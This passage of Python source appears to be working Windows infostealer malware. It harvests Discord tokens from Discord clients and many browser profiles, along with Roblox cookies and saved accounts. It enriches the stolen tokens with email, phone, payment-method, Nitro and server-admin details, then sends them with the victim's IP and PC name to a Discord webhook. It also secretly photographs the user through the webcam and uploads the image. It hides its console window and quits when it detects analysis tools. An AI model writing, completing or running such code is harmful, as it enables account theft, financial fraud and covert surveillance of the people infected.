    em = jstr(body, b'"email":')
    ph = jstr(body, b'"phone":')
    loc = jstr(body, b'"locale":')
    ver = jbool(body, b'"verified":')
    mfa = jbool(body, b'"mfa_enabled":')
    _, flags = jnum(body, b'"flags":')

    # ---- guilds
    _, gbody = fg.result()
    state = {"count": 0, "adm": 0}
    admin = []
    if gbody:
        state, admin = collect_guilds(gbody)

    extras = {}
    if admin and MAX_GUILD_FETCH:
        futs = []
        for i, (_, _, gid) in enumerate(admin[:MAX_GUILD_FETCH]):
            futs.append((i, AUX.submit(vanity_of, token, gid)))
        for i, f in futs:
            try:
                v = f.result()
            except Exception:
                v = ""
            if v:
                extras[i] = v

    gcount = state["count"]
    infos = []
    for i, (nm, mc, _) in enumerate(admin[:MAX_GUILD_LIST]):
        name = nm.decode("utf-8", "replace")
        extra = extras.get(i, "")
        if mc is not None:
            infos.append("\nㅤ- [%s]: %d%s" % (name, mc, extra))
        else:
            infos.append("\nㅤ- [%s]: ?%s" % (name, extra))
    if not infos:
        infos.append("No admin guilds" if gcount else "No guilds")
    elif state["adm"] > len(infos):
        infos.append("\nㅤ- (+%d more)" % (state["adm"] - len(infos)))
    glines = "".join(infos)

    # ---- nitro
    nitro = False
    exp = ""
    _, sub = fs.result()
    if sub:
        pe = jstr(sub, b'"current_period_end":')
        if pe:
            nitro = True
            st = parse_iso(pe.decode("utf-8", "replace"))
            if st:
                exp = fmt_st(st)

    avail = 0
    blist = []
    _, bs = fl.result()
    if bs:
        now = time.mktime(time.gmtime())
        p = 0
        while True:
            p = bs.find(b'"cooldown_ends_at":', p)
            if p < 0:
                break
            p += 19
            while p < len(bs) and bs[p] in b' "':
                p += 1
            iso = bytearray()
            while p < len(bs) and bs[p] not in b'",}' and len(iso) < 39:
                iso.append(bs[p])
                p += 1
            iso = iso.decode("utf-8", "replace")
            if iso.startswith("null"):
                blist.append("ㅤ- Available now\n")
                avail += 1
                continue
            st = parse_iso(iso)
            if st and time.mktime(st) <= now:
                blist.append("ㅤ- Available now\n")
                avail += 1
            elif st:
                blist.append("ㅤ- Available on %s\n" % fmt_st(st))
    blist_s = "".join(blist)

    # ---- payment methods
    pm = 0
    valid = 0
    types = []
    _, pay = fp.result()
    if pay:
        p = 0
        while True:
            p = pay.find(b'"type":', p)
            if p < 0:
                break
            found, t = jnum(pay[p:], b'"type":')
            if not found:
                p += 7
                continue
            nx = pay.find(b'"type":', p + 7)
            seg = pay[p:] if nx < 0 else pay[p:nx]
            bad = jstr(seg, b'"invalid":') == b"true"
            if t == 1:
                types.append("CreditCard ")
                pm += 1
                if not bad:
                    valid += 1
            elif t == 2:
                types.append("PayPal ")
                pm += 1
                if not bad:
                    valid += 1
            p += 7

    ip = get_ip() or "None"
    vs = "True" if ver == 1 else "False" if ver == 0 else "None"
    ms = "True" if mfa == 1 else "False" if mfa == 0 else "None"
    email = em.decode("utf-8", "replace") if em else "None"
    phone = ph.decode("utf-8", "replace") if ph else "None"
    locale = loc.decode("utf-8", "replace") if loc else "None"

    head = ("```yaml\nUser ID: %s\nEmail: %s\nPhone Number: %s\n\nGuilds: %d\n"
            "Admin Permissions: " % (uid_s, email, phone, gcount))
    head_esc, head_over = esc_budget(head, DESC_BUDGET)

    tail = ("\n```yaml\nIP: %s\nUsername: %s\nPC Name: %s\nToken Location: %s\n"
            "```Token:\n ||`%s`||" % (
                ip, os.environ.get("USERNAME") or "?",
                os.environ.get("COMPUTERNAME") or "?", platform, token))
    tail_esc, _ = esc_budget(tail, DESC_BUDGET)

    mid = ("``` ```yaml\nMFA Enabled: %s\nFlags: %d\nLocale: %s\nVerified: %s\n"
           "```" % (ms, flags, locale, vs))
    if nitro:
        mid += ("\nNitro Informations:\n```yaml\nHas Nitro: True\n"
                "Expiration Date: %s\nBoosts Available: %d\n%s```" % (
                    exp or "None", avail, blist_s))
    elif avail:
        mid += ("\nNitro Informations:\n```yaml\nBoosts Available: %d\n%s```"
                % (avail, blist_s))
    if pm:
        mid += ("\nPayment Methods:\n```yaml\nAmount: %d\nValid Methods: %d "
                "method(s)\nType: %s\n```" % (pm, valid, "".join(types)))
    mid_esc, _ = esc_budget(mid, DESC_BUDGET // 2)

    room = (DESC_BUDGET - len(head_esc.encode("utf-8"))
            - len(mid_esc.encode("utf-8")) - len(tail_esc.encode("utf-8")) - 8)
    if room >= GUILD_MIN:
        g_esc, g_over = esc_budget(glines, room)
        if g_over:
            g_esc += "\\n...(truncated)"
    else:
        g_esc = "(+%d more)" % state["adm"] if state["adm"] else ""

    desc = head_esc + g_esc + mid_esc + tail_esc
    if head_over:
        desc += "\\n...(truncated)"

    post_embeds([embed_raw("Discord user data: " + un.decode("utf-8", "replace"),
                           desc, 3092790)])
    sp_done(candidate)
    return True


def safe_process_token(tok, plat):
    try:
        return process_token(tok, plat)
    except Exception as exc:
        log("token failed: %r" % (exc,))
        return False


# ------------------------------------------------------------------ webcam
def json_escape(s):
    o = []
    for ch in s:
        if ch in ('"', "\\"):
            o.append("\\" + ch)
        elif ch == "\n":
            o.append("\\n")
        elif ch != "\r":
            o.append(ch)
    return "".join(o)


def cam_hostname():
    buf = ctypes.create_string_buffer(256)
    size = wintypes.DWORD(256)
    if kernel32.GetComputerNameExA(COMPUTER_NAME_DNS_HOSTNAME, buf,
                                   ctypes.byref(size)) and buf.value:
        return buf.value.decode("utf-8", "replace")
    size = wintypes.DWORD(256)
    if kernel32.GetComputerNameA(buf, ctypes.byref(size)) and buf.value:
        return buf.value.decode("utf-8", "replace")
    return "unknown-host"


def cam_upload(data, fname, mime):
    host = json_escape(cam_hostname())
    ts = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())

    payload = ('{"username":"Smack",'
               '"attachments":[{"id":0,"filename":"%s"}],'
               '"embeds":[{"title":"%s","color":%d,"timestamp":"%s",'
               '"image":{"url":"attachment://%s"},'
               '"footer":{"text":"Camera"}}]}' % (fname, host, CAM_COLOR, ts,
                                                  fname))

    body = bytearray()
    body += ("--%s\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n"
             "Content-Type: application/json\r\n\r\n%s\r\n" % (
                 CAM_BOUNDARY, payload)).encode("utf-8")
    body += ("--%s\r\nContent-Disposition: form-data; name=\"files[0]\"; "
             "filename=\"%s\"\r\nContent-Type: %s\r\n\r\n" % (
                 CAM_BOUNDARY, fname, mime)).encode("utf-8")
    body += data
    body += ("\r\n--%s--\r\n" % CAM_BOUNDARY).encode("utf-8")

    status, _ = http_req(
        "discord.com", wh(), body=bytes(body),
        ctype="multipart/form-data; boundary=%s" % CAM_BOUNDARY)
    if status not in (200, 204):
        log("cam upload failed: %s" % status)
    return status in (200, 204)


def _open_cam(cv2):
    seen = []
    for idx in (CAM_DEVICE - 1, 0, 1, 2):
        if idx in seen:
            continue
        seen.append(idx)
        for backend in (cv2.CAP_DSHOW, cv2.CAP_ANY):
            try:
                cap = cv2.VideoCapture(idx, backend)
            except Exception:
                continue
            if cap.isOpened():
                return cap
            cap.release()
    return None


def _grab(cv2, cap):
    for _ in range(CAM_WARMUP):
        cap.read()
    time.sleep(CAM_DELAY_MS / 1000.0)
    end = time.time() + 6.0
    fallback = None
    while time.time() < end:
        ok, f = cap.read()
        if ok and f is not None and getattr(f, "size", 0):
            if float(f.mean()) > 1.0:
                return f
            if fallback is None:
                fallback = f
        time.sleep(0.02)
    return fallback


def capture_and_send():
    try:
        import cv2
    except ImportError:
        log("opencv-python missing, skipping webcam")
        return False

    cap = _open_cam(cv2)
    if cap is None:
        log("no camera device")
        return False
    try:
        frame = _grab(cv2, cap)
        if frame is None:
            log("no frame")
            return False
        ok, enc = cv2.imencode(".png", frame)
        if ok:
            return cam_upload(enc.tobytes(), "image.png", "image/png")
        ok, enc = cv2.imencode(".bmp", frame)
        if ok:
            return cam_upload(enc.tobytes(), "image.bmp", "image/bmp")
        return False
    except Exception as exc:
        log("camera failed: %r" % (exc,))
        return False
    finally:
        cap.release()


# ------------------------------------------------------------------ analyst
def looks_like_analyst():
    for mod in ANALYST_MODULES:
        if kernel32.GetModuleHandleA(mod):
            return True
    user = (os.environ.get("USERNAME") or "").lower()
    return user in ANALYST_USERS


# ------------------------------------------------------------------ targets
APP_TARGETS = [
    ("Discord", "\\discord"),
    ("Discord Canary", "\\discordcanary"),
    ("Discord PTB", "\\discordptb"),
    ("Discord Development", "\\discorddevelopment"),
    ("Lightcord", "\\Lightcord"),
]

FLAT_BROWSERS = [
    ("Opera", "\\Opera Software\\Opera Stable"),
    ("Opera GX", "\\Opera Software\\Opera GX Stable"),
]

PROFILE_ROOTS = [
    ("Chrome", "\\Google\\Chrome\\User Data", "chrome"),
    ("Chrome SxS", "\\Google\\Chrome SxS\\User Data", "chrome_sxs"),
    ("Microsoft Edge", "\\Microsoft\\Edge\\User Data", "edge"),
    ("Brave", "\\BraveSoftware\\Brave-Browser\\User Data", "brave"),
    ("Vivaldi", "\\Vivaldi\\User Data", None),
    ("Yandex", "\\Yandex\\YandexBrowser\\User Data", None),
    ("Uran", "\\uCozMedia\\Uran\\User Data", None),
    ("Iridium", "\\Iridium\\User Data", None),
    ("Amigo", "\\Amigo\\User Data", None),
    ("Torch", "\\Torch\\User Data", None),
    ("Kometa", "\\Kometa\\User Data", None),
    ("Orbitum", "\\Orbitum\\User Data", None),
    ("CentBrowser", "\\CentBrowser\\User Data", None),
    ("7Star", "\\7Star\\7Star\\User Data", None),
    ("Sputnik", "\\Sputnik\\Sputnik\\User Data", None),
    ("Epic Privacy Browser", "\\Epic Privacy Browser\\User Data", None),
]


def is_profile_dir(n):
    low = n.lower()
    return low in ("default", "guest profile") or low.startswith("profile")


def iter_profiles(root):
    out = []
    try:
        with os.scandir(root) as it:
            for e in it:
                if e.is_dir() and is_profile_dir(e.name):
                    out.append(e.path)
    except OSError:
        pass
    return out


def iter_firefox(appdata):
    out = []
    try:
        with os.scandir(os.path.join(appdata, S_MOZ, S_FF, S_PROF)) as it:
            for e in it:
                if e.is_dir():
                    out.append(e.path)
    except OSError:
        pass
    return out


def build_jobs(L, R):
    jobs = []
    if R:
        for name, sub in APP_TARGETS:
            p = R + sub
            if os.path.isdir(p):
                jobs.append((p, name, False, None))
        for name, sub in FLAT_BROWSERS:
            p = R + sub
            if os.path.isdir(p):
                jobs.append((p, name, True, None))
    if L:
        for name, sub, browser in PROFILE_ROOTS:
            root = L + sub
            if os.path.isdir(root):
                for prof in iter_profiles(root):
                    jobs.append((prof, "%s (%s)" % (name,
                                                    os.path.basename(prof)),
                                 True, browser))
    if R:
        for prof in iter_firefox(R):
            jobs.append((prof, "Firefox", True, "firefox"))
    return jobs


def _proc_init():
    try:
        ole32.CoInitializeEx(None, COINIT_APARTMENTTHREADED)
    except Exception:
        pass


def scan_all(jobs):
    if SCAN_PROCS <= 0:
        with ThreadPoolExecutor(max_workers=4) as ex:
            futs = [ex.submit(scan_tokens_dir, j) for j in jobs]
            for f in as_completed(futs):
                try:
                    yield f.result()
                except Exception as exc:
                    log("scan job: %r" % (exc,))
        return
    try:
        with ProcessPoolExecutor(max_workers=SCAN_PROCS,
                                 initializer=_proc_init) as ex:
            futs = [ex.submit(scan_tokens_dir, j) for j in jobs]
            for f in as_completed(futs):
                try:
                    yield f.result()
                except Exception as exc:
                    log("scan job: %r" % (exc,))
    except Exception as exc:
        log("process pool unavailable (%r), falling back to threads" % (exc,))
        with ThreadPoolExecutor(max_workers=SCAN_PROCS) as ex:
            futs = [ex.submit(scan_tokens_dir, j) for j in jobs]
            for f in as_completed(futs):
                try:
                    yield f.result()
                except Exception:
                    pass


def submit_pairs(pairs):
    n = 0
    for tok, plat in pairs:
        if not (30 <= len(tok) < 200 and len(plat) < 64):
            continue
        key = (tok, plat)
        with seen_lock:
            if key in seen_cand:
                continue
            seen_cand.add(key)
        ts = tok.decode("utf-8", "replace")
        ps = plat.decode("utf-8", "replace")
        sp_add(ts, ps)
        VALIDATE.submit(safe_process_token, ts, ps)
        n += 1
    return n


# ------------------------------------------------------------------ main
def run():
    global VALIDATE, AUX

    if HIDE_CONSOLE:
        hwnd = kernel32.GetConsoleWindow()
        if hwnd:
            user32.ShowWindow(hwnd, SW_HIDE)

    mtx = None
    if not NO_MUTEX:
        mtx = kernel32.CreateMutexA(None, False, MUTEX_NAME)
        if mtx and ctypes.get_last_error() == ERROR_ALREADY_EXISTS:
            kernel32.CloseHandle(mtx)
            log("already running")
            return 0

    try:
        if looks_like_analyst() and not FORCE_RUN:
            log("analyst environment, bailing")
            return 0

        if START_JITTER:
            time.sleep((kernel32.GetTickCount() % 800) / 1000.0)

        ole32.CoInitializeEx(None, COINIT_APARTMENTTHREADED)
        log("start")

        threading.Thread(target=_prefetch_ip, daemon=True).start()
        threading.Thread(target=capture_and_send, daemon=True).start()
        threading.Thread(target=_flusher, daemon=True).start()

        VALIDATE = ThreadPoolExecutor(max_workers=MAX_WORKERS)
        AUX = ThreadPoolExecutor(max_workers=AUX_WORKERS)

        try:
            # ---- resume queue first, so network work overlaps the scan
            pend = sp_pending()
            for tok, plat in pend:
                tb, pb = tok.encode(), plat.encode()
                with seen_lock:
                    seen_cand.add((tb, pb))
                VALIDATE.submit(safe_process_token, tok, plat)
            log("spool resumed: %d" % len(pend))

            L = os.environ.get("LOCALAPPDATA")
            R = os.environ.get("APPDATA")

            if L and R:
                cookies = grab_roblox()
                if cookies:
                    log("roblox cookies: %d" % len(cookies))
                    send_roblox(cookies)

                creds = bytearray()
                grab_saved_accounts(creds)
                pairs = []
                for line in bytes(creds).split(b"\n"):
                    if not line:
                        continue
                    us = line.find(b"\x1f")
                    if us < 0:
                        continue
                    pairs.append((line[:us], line[us + 1:]))
                submit_pairs(pairs)

                jobs = build_jobs(L, R)
                log("scan jobs: %d" % len(jobs))
                total = 0
                for res in scan_all(jobs):
                    total += submit_pairs(res)
                log("new candidates: %d" % total)

            VALIDATE.shutdown(wait=True)
            AUX.shutdown(wait=True)
            _eb_stop.set()
            flush_embeds()
            sp_compact()
            log("done")
            return 0
        finally:
            _eb_stop.set()
            try:
                VALIDATE.shutdown(wait=False)
            except Exception:
                pass
            try:
                AUX.shutdown(wait=False)
            except Exception:
                pass
    finally:
        if mtx:
            kernel32.CloseHandle(mtx)


if __name__ == "__main__":
    sys.exit(run())
